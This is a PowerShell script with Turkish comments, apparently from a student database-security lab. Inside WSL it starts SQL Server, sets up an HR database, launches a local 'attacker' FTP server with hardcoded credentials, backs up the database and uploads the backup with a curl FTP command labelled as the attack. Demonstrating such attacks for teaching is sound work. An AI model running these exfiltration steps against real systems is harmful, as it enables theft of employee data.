# === 09 — B4: Veri sizdirma (FTP) ===
# FTP sunucusunu baslatir, HR yedegini alir, FTP ile sizdirir, sonucu gosterir.
$D   = 'Ubuntu-22.04'
$SQL = '/mnt/c/Users/Sait/Documents/bilisim-kulubu/vt-guvenligi-odev/calistir/sql'

Write-Host "==> SQL Server baslatiliyor..." -ForegroundColor Cyan
wsl -d $D -u root bash -lc "systemctl start mssql-server; sleep 5" | Out-Null

Write-Host "==> HR veritabani hazir ediliyor (yoksa olusturulur)..." -ForegroundColor Cyan
wsl -d $D -u root bash -lc "q -i '$SQL/sqli_kurulum.sql'" | Out-Null

Write-Host "==> Saldirganin FTP sunucusu baslatiliyor (127.0.0.1:21, hacker/Parola123!)..." -ForegroundColor Red
Start-Process -FilePath wsl -ArgumentList "-d $D -u root --exec /usr/bin/bash /root/lab/host/run_ftp.sh" -WindowStyle Hidden
Start-Sleep 3

Write-Host "==> HR yedegi aliniyor (.bak)..." -ForegroundColor Cyan
wsl -d $D -u root bash -lc "q -i '$SQL/exfil_backup.sql'"

Write-Host "==> SALDIRI: yedek FTP ile sizdiriliyor..." -ForegroundColor Red
wsl -d $D -u root bash -lc "rm -f /root/lab/host/EXFIL_DROP/HR.bak; curl -s --connect-timeout 5 --max-time 30 -T /var/opt/mssql/data/HR_exfil.bak 'ftp://hacker:Parola123!@127.0.0.1:21/HR.bak' && echo '>>> yuklendi'"

Write-Host "==> SIZDIRILAN DOSYA (EXFIL_DROP):" -ForegroundColor Green
wsl -d $D -u root bash -lc "ls -la /root/lab/host/EXFIL_DROP/"
wsl -d $D -u root bash -lc "pkill -f ftp_server.py 2>/dev/null; echo '(FTP sunucusu durduruldu)'"
